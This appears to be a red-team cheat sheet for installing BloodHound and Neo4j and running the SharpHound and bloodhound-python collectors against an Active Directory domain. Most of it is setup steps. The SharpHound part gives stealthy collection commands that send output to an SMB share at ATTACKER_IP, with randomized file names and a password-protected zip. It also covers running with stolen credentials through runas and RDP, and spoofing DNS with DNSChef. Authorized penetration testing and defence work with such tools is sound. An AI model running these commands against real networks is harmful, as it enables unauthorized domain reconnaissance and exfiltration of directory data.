# Bloodhound

## Installation

**Windows**

### 1) Download and install Java Oracle JDK 11 

Link: https://www.oracle.com/java/technologies/javase-jdk11-downloads.html (Register acccount)

```
.\jdk-11.0.17_windows-x64_bin.exe /s
```

### 2) Download and install Neo4j

Link: https://neo4j.com/download-center/#community

```
Expand-Archive .\neo4j-community-4.4.16-windows.zip .
```
```
.\neo4j-community-4.4.16\bin\neo4j.bat install-service
```
Ensure your JAVA_HOME environment variable is set to the JDK folder (example: C:\Program Files\Java\jdk-11.0.17).

### 3) Start service

```
net start neo4j
```

### 4) Configure Noe4j Database

Open a web browser and navigate to http://localhost:7474/

Authenticate with the default credentials:

```
neo4j:neo4j
```

Leave database empty and ince prompted, change password.

### 5) Download and install Bloodhound GUI

Link: https://github.com/BloodHoundAD/BloodHound/releases

Unzip the folder, and double click Bloodhound.exe

Authenticate with the Noe4j credentials and BOOM.

**Linux**

### 1) Download and install Java Oracle JDK 11 

Update APT sources to install Java

```
echo "deb http://httpredir.debian.org/debian stretch-backports main" | sudo tee -a /etc/apt/sources.list.d/stretch-backports.list
```
```
sudo apt-get Update
```

### 2) Install Neo4j

Update APT sources to install Neo4j

```
wget -O - https://debian.neo4j.com/neotechnology.gpg.key | sudo apt-key add -
```
```
echo 'deb https://debian.neo4j.com stable 4.4' | sudo tee -a /etc/apt/sources.list.d/neo4j.list
```
```
sudo apt-get Update
```

If not installed:
```
sudo apt-get install apt-transport-https
```

Install Neo4j

```
sudo apt install neo4j -y
```

### 3) Change Java version to 11

Choose the right option by pressing the number as shown

```
sudo update-alternatives --config java
```

### 4) Run Neo4j as console

```
sudo neo4j console
```

### 5) Run Neo4j service

Start

```
sudo systemctl start neo4j
```

Stop

```
sudo systemctl stop neo4j
```

(Note: It is very common for people to host Neo4j on a Linux system but use the BloodHound GUI on a different system. Neo4j, by default, only allows local connections. To allow remote connections, open the neo4j configuration file located at /etc/neo4j/neo4j.conf and edit this line:

```
#dbms.default_listen_address=0.0.0.0
```

Remove the # character to uncomment the line. Save the file, then start neo4j up again)

### 6) Configure Noe4j database

Same steps as Windows part.

### 7) Download and install Bloodhound GUI

Link: https://github.com/BloodHoundAD/BloodHound/releases

Unzip folder, then run

```
unzip BloodHound-linux-x64.zip 
```
```
bloodhound --no-sandbox
```

Authenticate with your Neo4j credentials and BOOM!

## Update

### 1) Update Neo4j

```
wget -O - https://debian.neo4j.com/neotechnology.gpg.key | sudo apt-key add -
```
```
echo 'deb https://debian.neo4j.com stable 4.4' | sudo tee -a /etc/apt/sources.list.d/neo4j.list
```
```
sudo apt-get update
```

### 2) Install Neo4j

```
sudo apt install neo4j
```

## Recover Neo4j credentials

### 1) Stop neo4j

```
sudo systemctl stop neo4j
```

### 2) Edit  /etc/neo4j/neo4j.conf, and uncomment dbms.security.auth_enabled=false.

### 3) Start Neo4j

```
sudo neo4j console
```

### 4) Navigate to http://localhost:7474/ and click Connect to log in without credentials.

### 5) Set a new password for the neo4j account

```
ALTER USER neo4j SET PASSWORD 'Password123';
```

### 6) Stop neo4j service

### 7) Edit /etc/neo4j/neo4j.conf, and comment out the dbms.security.auth_enabled=false.

### 8) Start Neo4j and use the new password.

# SharpHound

### From the target machine:

#### 1) Default collection method

(Default collection method is "All")

```
Sharphound.exe --CollectionMethods METHODS --Domain DOMAIN
```

OR in case the above command doesn't work, try to use SharpHound via LDAP credentials

```
.\SharpHound.exe --outputdirectory c:\temp --ldapusername USERNAME --ldappassword PASS
```

### 2) Randomize and hide SharpHound output

Open an SMB server on attacker machine

```
sudo impacket-smbserver share ./ -smb2support -user test -password test
```

Connect to attacke rshare from victim machine

```
net use \\ATTACKER_IP\share /user:test test
```

Run SharpHound

```
SharpHound.exe --memcache --outputdirectory \\ATTACKER_IP\share\ --zippassword ZIP_PASS --outputprefix PWN --randomfilesnames
```


#### 3) Collect Bloodhound.zip file

### Bonus: Session collection

Search sessions for the following hour and query each computer every minute

```
SharpHound.exe -c Session --loop --loopduration 01:00:00 --loopinterval 00:01:00
```

### Bonus 2: Run from Non-Domain-Joined Systems

Connect via RDP to a target machine

```
xfreerdp /v:IP:3389 /u:USERNAME /p:PASSWORD /dynamic-resolution /drive:.,linux
```

Configure the DNS Server to the Domain Controller internal IP.

```
Control Panel -> Network and Internet -> Network connections -> Ethernet0 (example) -> Networking -> TCP/IPv4 Properties -> Use the following DNS Server addresses: DC_IP
```

Authenticate to an AD account with RunAs

```
runas /netonly /user:DOMAIN\username cmd.exe
```

Confirm authentication

```
net view \\domain.local\
```

Run SharpHound

```
SharpHound.exe -d domain.local
```


### From attacking machine:

#### 1) 

```
sudo neo4j console start
```

#### 2) 

```
bloodhound --no-sandbox
```

#### 3) Use default credentials (neo4j:neo4j) Or you can go to http://localhost:7474 to change default credentials

#### 4) Drag and drop zip file in Bloodhound GUI

#### 5) EZ ENUMERATION!1!1!!!1!

## BENEFITS

#### 1) GUI

#### 2) Shows attack paths

#### 3) More profound insights into AD Objects

## DRAWBACKS

#### 1) Requires Sharphound which is VERY noisy

## USAGE OF BLOODHOUND REMOTELY

Linux

#### 1) 
```
bloodhound-python -d DOMAIN.LOCAL -u 'USER' -p 'PASSWORD -dc DC.DOMAIN.LOCAL -c all -ns IP --zip
```

### TIP: If you receive DNS errors, you can set up a fake DNS server with the DNSChef tool https://github.com/iphelix/dnschef

#### 2) 

```
python3 dnschef.py --fakeip TARGET_IP --nameserver TARGET_IP
```

#### 3) 

```
bloodhound-python -d DOMAIN.LOCAL -u 'USER' -p 'PASSWORD' -dc DC.DOMAIN.LOCAL -c all -ns 127.0.0.1
```

## BLOODHOUND CYPHER QUERIES CHEATSHEET

### https://raw.githubusercontent.com/LuemmelSec/Custom-BloodHound-Queries/main/README.md
